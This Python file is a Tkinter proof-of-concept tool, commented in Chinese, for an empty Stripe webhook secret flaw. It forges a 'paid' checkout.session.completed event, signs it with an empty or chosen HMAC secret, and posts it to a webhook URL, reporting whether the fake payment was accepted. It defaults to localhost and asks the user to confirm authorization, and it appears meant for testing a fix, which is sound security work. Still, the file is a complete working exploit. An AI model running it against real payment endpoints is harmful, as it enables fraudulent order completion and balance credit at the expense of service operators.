#!/usr/bin/env python3
"""
Stripe Webhook 空密钥漏洞 GUI POC。

本工具每次只发送一个伪造的 checkout.session.completed webhook。
仅用于本地环境或已获得明确授权的测试环境。
"""

from __future__ import annotations

import hashlib
import hmac
import json
import threading
import time
import tkinter as tk
from tkinter import messagebox, scrolledtext, ttk
import urllib.error
import urllib.request


DEFAULT_TARGET = "http://127.0.0.1:3000/api/stripe/webhook"


def build_payload(reference_id: str, amount_total: int, currency: str) -> bytes:
    event = {
        "id": "evt_poc_empty_webhook_secret",
        "object": "event",
        "api_version": "2025-02-24.acacia",
        "created": int(time.time()),
        "type": "checkout.session.completed",
        "data": {
            "object": {
                "id": "cs_test_poc_empty_webhook_secret",
                "object": "checkout.session",
                "client_reference_id": reference_id,
                "customer": "cus_poc_empty_webhook_secret",
                "status": "complete",
                "payment_status": "paid",
                "amount_total": amount_total,
                "currency": currency.lower(),
            }
        },
    }
    return json.dumps(event, separators=(",", ":"), sort_keys=True).encode("utf-8")


def stripe_signature(payload: bytes, secret: str, timestamp: int) -> str:
    signed_payload = f"{timestamp}.".encode("utf-8") + payload
    digest = hmac.new(secret.encode("utf-8"), signed_payload, hashlib.sha256).hexdigest()
    return f"t={timestamp},v1={digest}"


def is_local_target(url: str) -> bool:
    return (
        url.startswith("http://127.0.0.1:")
        or url.startswith("http://localhost:")
        or url.startswith("http://[::1]:")
    )


def send_request(target: str, payload: bytes, signature: str, timeout: float) -> tuple[int, str]:
    request = urllib.request.Request(
        target,
        data=payload,
        method="POST",
        headers={
            "Content-Type": "application/json",
            "Stripe-Signature": signature,
            "User-Agent": "new-api-empty-stripe-secret-gui-poc/1.0",
        },
    )
    try:
        with urllib.request.urlopen(request, timeout=timeout) as response:
            body = response.read().decode("utf-8", errors="replace")
            return response.status, body
    except urllib.error.HTTPError as exc:
        body = exc.read().decode("utf-8", errors="replace")
        return exc.code, body
    except urllib.error.URLError as exc:
        return 0, f"请求失败：{exc.reason}"


class StripePocApp(tk.Tk):
    def __init__(self) -> None:
        super().__init__()
        self.title("Stripe Webhook 空密钥 POC")
        self.geometry("980x760")
        self.minsize(820, 620)

        self.target_var = tk.StringVar(value=DEFAULT_TARGET)
        self.reference_var = tk.StringVar(value="ref_poc_do_not_use_real_order")
        self.amount_var = tk.StringVar(value="100")
        self.currency_var = tk.StringVar(value="usd")
        self.secret_var = tk.StringVar(value="")
        self.timeout_var = tk.StringVar(value="10")
        self.allow_remote_var = tk.BooleanVar(value=False)
        self.auth_confirm_var = tk.BooleanVar(value=False)

        self._build_ui()

    def _build_ui(self) -> None:
        root = ttk.Frame(self, padding=16)
        root.pack(fill=tk.BOTH, expand=True)

        form = ttk.LabelFrame(root, text="请求参数")
        form.pack(fill=tk.X)
        form.columnconfigure(1, weight=1)

        self._row(form, 0, "Webhook 地址", self.target_var)
        self._row(form, 1, "订单 Reference ID", self.reference_var)
        self._row(form, 2, "金额小单位 amount_total", self.amount_var)
        self._row(form, 3, "币种 currency", self.currency_var)
        self._row(form, 4, "签名密钥 secret", self.secret_var, show="")
        self._row(form, 5, "超时时间（秒）", self.timeout_var)

        checks = ttk.Frame(form)
        checks.grid(row=6, column=0, columnspan=3, sticky="ew", padx=8, pady=8)
        ttk.Checkbutton(
            checks,
            text="允许公网/非本地目标",
            variable=self.allow_remote_var,
        ).pack(side=tk.LEFT, padx=(0, 20))
        ttk.Checkbutton(
            checks,
            text="我确认已获得该目标测试授权",
            variable=self.auth_confirm_var,
        ).pack(side=tk.LEFT)

        buttons = ttk.Frame(root)
        buttons.pack(fill=tk.X, pady=(12, 8))
        ttk.Button(buttons, text="预览 Payload", command=self.preview_payload).pack(side=tk.LEFT)
        ttk.Button(buttons, text="发送请求", command=self.send_clicked).pack(side=tk.LEFT, padx=8)
        ttk.Button(buttons, text="清空输出", command=self.clear_output).pack(side=tk.LEFT)

        notes = ttk.LabelFrame(root, text="结果判断")
        notes.pack(fill=tk.X, pady=(4, 8))
        guide = (
            "403：空密钥修复生效。400：签名被拒绝，通常是服务端配置了非空 webhook secret。"
            "200：请求被接受，需要立刻检查测试订单和测试账号余额。"
            "无响应：网络、WAF、反向代理、证书或超时问题。"
        )
        ttk.Label(notes, text=guide, wraplength=920, justify=tk.LEFT).pack(anchor="w", padx=8, pady=8)

        output_frame = ttk.LabelFrame(root, text="输出")
        output_frame.pack(fill=tk.BOTH, expand=True)
        self.output = scrolledtext.ScrolledText(output_frame, wrap=tk.WORD, height=20)
        self.output.pack(fill=tk.BOTH, expand=True, padx=8, pady=8)

    def _row(
        self,
        parent: ttk.LabelFrame,
        row: int,
        label: str,
        variable: tk.StringVar,
        show: str | None = None,
    ) -> None:
        ttk.Label(parent, text=label).grid(row=row, column=0, sticky="w", padx=8, pady=6)
        entry = ttk.Entry(parent, textvariable=variable, show=show)
        entry.grid(row=row, column=1, columnspan=2, sticky="ew", padx=8, pady=6)

    def clear_output(self) -> None:
        self.output.delete("1.0", tk.END)

    def log(self, message: str) -> None:
        self.output.insert(tk.END, message + "\n")
        self.output.see(tk.END)

    def collect_request(self) -> tuple[str, bytes, str, float] | None:
        target = self.target_var.get().strip()
        reference_id = self.reference_var.get().strip()
        currency = self.currency_var.get().strip()
        secret = self.secret_var.get()

        if not target:
            messagebox.showerror("缺少目标地址", "必须填写 Webhook 地址。")
            return None
        if not reference_id:
            messagebox.showerror("缺少订单号", "必须填写订单 Reference ID。")
            return None
        try:
            amount_total = int(self.amount_var.get().strip())
        except ValueError:
            messagebox.showerror("金额格式错误", "amount_total 必须是整数。")
            return None
        if amount_total < 0:
            messagebox.showerror("金额格式错误", "amount_total 不能是负数。")
            return None
        try:
            timeout = float(self.timeout_var.get().strip())
        except ValueError:
            messagebox.showerror("超时时间错误", "超时时间必须是数字。")
            return None
        if timeout <= 0:
            messagebox.showerror("超时时间错误", "超时时间必须大于 0。")
            return None

        timestamp = int(time.time())
        payload = build_payload(reference_id, amount_total, currency)
        signature = stripe_signature(payload, secret, timestamp)
        return target, payload, signature, timeout

    def preview_payload(self) -> None:
        request_data = self.collect_request()
        if request_data is None:
            return
        target, payload, signature, _ = request_data
        self.log("目标地址：" + target)
        self.log("Stripe-Signature: " + signature)
        self.log("Payload 内容：")
        self.log(json.dumps(json.loads(payload.decode("utf-8")), indent=2, ensure_ascii=False))
        self.log("")

    def send_clicked(self) -> None:
        request_data = self.collect_request()
        if request_data is None:
            return
        target, payload, signature, timeout = request_data
        if not self.auth_confirm_var.get():
            messagebox.showerror("需要确认授权", "请先确认你已获得该目标的测试授权。")
            return
        if not self.allow_remote_var.get() and not is_local_target(target):
            messagebox.showerror("公网目标已拦截", "如需测试授权公网环境，请勾选“允许公网/非本地目标”。")
            return

        self.log("正在发送 POST 请求：" + target)
        self.log("Stripe-Signature: " + signature)
        thread = threading.Thread(
            target=self._send_background,
            args=(target, payload, signature, timeout),
            daemon=True,
        )
        thread.start()

    def _send_background(self, target: str, payload: bytes, signature: str, timeout: float) -> None:
        status, body = send_request(target, payload, signature, timeout)
        self.after(0, self._display_result, status, body)

    def _display_result(self, status: int, body: str) -> None:
        self.log("HTTP 状态码：" + (str(status) if status else "无响应"))
        if body:
            self.log("响应内容：" + body)
        if status == 403:
            self.log("结果：观察到修复后的空密钥拒绝行为。")
        elif status == 400:
            self.log("结果：签名被拒绝。服务端可能配置了非空 Stripe webhook secret，或拒绝了该 payload。")
        elif status == 200:
            self.log("结果：请求被接受。请只检查预期的测试订单和测试用户余额。")
        else:
            self.log("结果：暂不能判断。请检查网络、反向代理、应用日志和测试订单状态。")
        self.log("")


def main() -> int:
    app = StripePocApp()
    app.mainloop()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
